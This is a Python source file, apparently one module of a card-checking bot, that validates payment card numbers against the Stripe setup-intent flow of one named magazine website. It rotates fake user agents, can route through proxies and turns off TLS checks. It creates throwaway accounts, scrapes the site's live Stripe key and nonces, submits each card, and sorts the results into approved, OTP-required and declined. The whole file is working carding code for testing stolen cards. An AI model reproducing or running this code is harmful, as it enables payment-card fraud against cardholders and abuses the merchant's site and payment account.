"""stripe_magazine.py — Stripe Auth (Openhouse Magazine) — standalone.

منقول من ZERO (v11app.py): register → add-payment-method → confirm setup intent.
موقع واحد ثابت: openhouse-magazine.com
"""

import re
import uuid
import time
import random
import logging

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from fake_useragent import UserAgent
    _ua = UserAgent()
except Exception:
    _ua = None

from gates.luma import get_cached_bin_info

logger = logging.getLogger(__name__)


def _user_agent():
    if _ua:
        try:
            return _ua.random
        except Exception:
            pass
    return random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    ])


LINK = "https://openhouse-magazine.com"


def _empty(card, msg, status="ERROR", elapsed=0):
    return {
        "status": "declined" if status in ("DECLINED", "ERROR") else "approved",
        "message": msg,
        "result_type": "CHARGE" if status == "APPROVED" else "DECLINED",
        "card_info": {},
        "proxy_ip": "Direct",
    }


def mejorstripe_mag(ccx, proxy_str=None):
    """Stripe Auth — openhouse-magazine.com. MONTANA-compatible."""
    start_time = time.time()

    try:
        parts = re.split(r'[/|\-_\s]+', ccx.strip())
        if len(parts) != 4:
            return _empty(ccx, "Invalid format")

        cc, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
        if len(yy) == 4:
            yy = yy[2:]
        formatted = f"{cc}|{mm}|{yy}|{cvv}"

        # BIN info
        try:
            bin_info = get_cached_bin_info(cc)
            card_info = {
                "scheme": bin_info.get("brand", "Unknown"),
                "type": bin_info.get("type", "Unknown"),
                "country_full_name": bin_info.get("country_name", "Unknown"),
                "country_flag": bin_info.get("country_flag", "🌍"),
                "country_code_2_char": bin_info.get("country_code", ""),
                "bank_name": bin_info.get("bank", "Unknown"),
                "level": bin_info.get("level", "Unknown"),
                "bin_format": bin_info.get("bin_format", f"{cc[:6]} - Unknown"),
            }
        except Exception:
            card_info = {}

        session = requests.Session()
        session.verify = False
        if proxy_str:
            try:
                from gates.luma import format_proxy_for_requests
                p = format_proxy_for_requests(proxy_str)
                if p:
                    session.proxies.update(p)
            except Exception:
                pass

        user = _user_agent()
        headers = {
            "user-agent": user,
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "pragma": "no-cache",
            "upgrade-insecure-requests": "1",
        }

        # 1) Get register nonce (with retry)
        r = None
        last_err = None
        for _attempt in range(3):
            try:
                r = session.get(f"{LINK}/my-account/", headers=headers, timeout=30)
                if r.status_code == 200:
                    break
                last_err = f"HTTP {r.status_code}"
            except Exception as e:
                last_err = str(e)[:100]
                time.sleep(1.5)
                continue

        if r is None or r.status_code != 200:
            # موقع واقع / محجوب → نرمي Exception عشان البوت يعيد المحاولة
            raise ConnectionError(f"Site unreachable: {last_err}")  

        m = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', r.text)
        if not m:
            raise ConnectionError("Site unreachable: no register nonce (site changed/blocked)")
        nonce = m.group(1)

        # 2) Register
        try:
            username = f"u_{uuid.uuid4().hex[:8]}"
            email = f"u_{uuid.uuid4().hex[:8]}@gmail.com"
            password = f"P_{uuid.uuid4().hex[:8]}!"
            session.post(
                f"{LINK}/my-account/",
                headers=headers,
                data={"username": username, "email": email, "password": password,
                      "woocommerce-register-nonce": nonce, "register": "Register"},
                timeout=30,
            )
        except Exception:
            pass

        # 3) Get payment page data
        try:
            r = session.get(f"{LINK}/my-account/add-payment-method/",
                            headers=headers, timeout=30)
            text = r.text
            pk_match = re.search(r'(pk_live_[A-Za-z0-9_-]+)', text)
            if not pk_match:
                raise ConnectionError("Site unreachable: no pk_live (blocked?)")
            pk_live = pk_match.group(1)
            acct_match = re.search(r'(acct_[A-Za-z0-9_-]+)', text)
            acct = f"&_stripe_account={acct_match.group(1)}" if acct_match else ""
            nonce_match = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', text)
            if not nonce_match:
                nonce_match = re.search(r'"createSetupIntentNonce":"(.*?)"', text)
            if not nonce_match:
                raise ConnectionError("Site unreachable: no setup nonce")
            addnonce = nonce_match.group(1)
        except Exception as e:
            return {"status": "declined", "message": f"Setup err: {str(e)[:60]}",
                    "result_type": "ERROR", "card_info": card_info,
                    "proxy_ip": "Direct"}

        # 4) Create payment method
        try:
            h = {
                "authority": "api.stripe.com",
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "user-agent": user,
            }
            data = (
                f"type=card&card[number]={cc}&card[cvc]={cvv}"
                f"&card[exp_year]={yy}&card[exp_month]={mm}"
                f"&allow_redisplay=unspecified"
                f"&billing_details[address][postal_code]=10080"
                f"&billing_details[address][country]=US"
                f"&payment_user_agent=stripe.js%2F6c35f76878%3B+stripe-js-v3"
                f"%2F6c35f76878%3B+payment-element%3B+deferred-intent"
                f"&key={pk_live}{acct}"
            )
            r = session.post("https://api.stripe.com/v1/payment_methods",
                             data=data, headers=h, timeout=30)
            rj = r.json()
            if "id" not in rj:
                err = rj.get("error", {}).get("message", "Stripe error")
                return {"status": "declined", "message": err[:120],
                        "result_type": "DECLINED", "card_info": card_info,
                        "proxy_ip": "Direct"}
            pm_id = rj["id"]
        except Exception as e:
            return {"status": "declined", "message": f"PM err: {str(e)[:60]}",
                    "result_type": "ERROR", "card_info": card_info,
                    "proxy_ip": "Direct"}

        # 5) Confirm setup intent
        try:
            h2 = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Referer": f"{LINK}/my-account/add-payment-method/",
                "Origin": LINK,
                "user-agent": user,
            }
            d2 = {
                "action": "wc_stripe_create_and_confirm_setup_intent",
                "wc-stripe-payment-method": pm_id,
                "wc-stripe-payment-type": "card",
                "_ajax_nonce": addnonce,
            }
            r = session.post(f"{LINK}/wp-admin/admin-ajax.php",
                             data=d2, headers=h2, timeout=30)
            txt = r.text
        except Exception as e:
            return {"status": "declined", "message": f"Confirm err: {str(e)[:60]}",
                    "result_type": "ERROR", "card_info": card_info,
                    "proxy_ip": "Direct"}

        # Parse response
        if "Your card was declined." in txt:
            return {"status": "declined", "message": "Card declined",
                    "result_type": "DECLINED", "card_info": card_info,
                    "proxy_ip": "Direct"}
        if "could not be set up for future usage" in txt:
            return {"status": "declined", "message": "Cannot be set up",
                    "result_type": "DECLINED", "card_info": card_info,
                    "proxy_ip": "Direct"}
        if "Your card number is incorrect" in txt:
            return {"status": "declined", "message": "Card number incorrect",
                    "result_type": "DECLINED", "card_info": card_info,
                    "proxy_ip": "Direct"}
        if "requires_action" in txt:
            return {"status": "approved", "message": "OTP Required",
                    "result_type": "OTP", "card_info": card_info,
                    "proxy_ip": "Direct"}
        if "success" in txt.lower() or "insufficient" in txt.lower():
            return {"status": "approved", "message": "Payment Method added",
                    "result_type": "CHARGE", "card_info": card_info,
                    "proxy_ip": "Direct"}

        # Fallback: try reading error json
        try:
            err = r.json().get("data", {}).get("error", {}).get("message", "")
            if err:
                return {"status": "declined", "message": err[:120],
                        "result_type": "DECLINED", "card_info": card_info,
                        "proxy_ip": "Direct"}
        except Exception:
            pass

        return {"status": "declined", "message": txt[:100] if txt else "Unknown",
                "result_type": "DECLINED", "card_info": card_info,
                "proxy_ip": "Direct"}

    except Exception as e:
        logger.error(f"[stripe_magazine] {e}")
        return {"status": "declined", "message": str(e)[:100],
                "result_type": "ERROR", "card_info": {},
                "proxy_ip": "Direct"}